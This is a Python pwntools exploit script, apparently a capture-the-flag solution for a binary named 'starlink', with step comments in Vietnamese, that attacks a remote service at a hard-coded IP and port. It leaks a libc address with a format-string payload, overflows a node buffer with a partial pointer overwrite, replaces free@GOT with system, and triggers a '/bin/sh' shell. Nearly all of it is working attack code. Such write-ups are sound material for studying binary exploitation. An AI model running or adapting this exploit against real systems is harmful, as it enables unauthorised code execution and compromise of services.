from pwn import *

context.log_level = 'info'
exe = ELF('./starlink')
libc = ELF('./libc.so.6')

# p = process(['./ld-linux-x86-64.so.2', './starlink'], env={"LD_PRELOAD": "./libc.so.6"})
p = remote('194.102.62.166', 25542)

LIBC_STATIC_OFFSET = 0x2a28b
# -----------------------------------------

def add_node(name, content):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"(max 24):\n", name)
    p.sendlineafter(b"(max 256):\n", content)

def update_node(old_name, new_content):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"update:\n", old_name)
    p.sendlineafter(b"content :\n", new_content)

def delete_node(name):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"delete:\n", name)

# ========================================
# BƯỚC 1: LEAK LIBC
# ========================================
p.sendlineafter(b"store \n", b"Desc")
p.sendlineafter(b"number ?\n", b"1")
p.sendafter(b"word\n", b"Secret")

# Gửi payload format string
p.sendafter(b"name ?\n", b"%29$p")

p.recvuntil(b"welcome ")
leak = int(p.recvline().strip(), 16)
log.success(f"Leaked Libc address: {hex(leak)}")

# Tính Libc Base và System
libc.address = leak - LIBC_STATIC_OFFSET
log.info(f"Libc Base: {hex(libc.address)}")
system_addr = libc.sym['system']
log.success(f"System @ {hex(system_addr)}")

# ========================================
# BƯỚC 2: TẠO NODE 1 (Tên là /bin/sh) VÀ OVERFLOW
# ========================================
# Đặt tên Node 1 là "/bin/sh" ngay từ đầu
add_node(b"/bin/sh", b"B")

fake_node_addr = 0x403fe7

# Ghi đè: 0x107 bytes padding + 3 byte địa chỉ fake node
payload = b"C" * 0x107
payload += p64(fake_node_addr)[:3] 

# Update Node "/bin/sh" để thực hiện overflow
update_node(b"/bin/sh", payload)

# ========================================
# BƯỚC 3: GHI ĐÈ FREE@GOT = SYSTEM
# ========================================
# Cập nhật Fake Node (chuỗi rỗng) bằng địa chỉ system
update_node(b"", p64(system_addr))

# ========================================
# BƯỚC 4: GET SHELL
# ========================================
# Gọi delete_node("/bin/sh") -> Tương đương system(địa_chỉ_node_1)
delete_node(b"/bin/sh")

log.success("Enjoy your shell!")
p.interactive()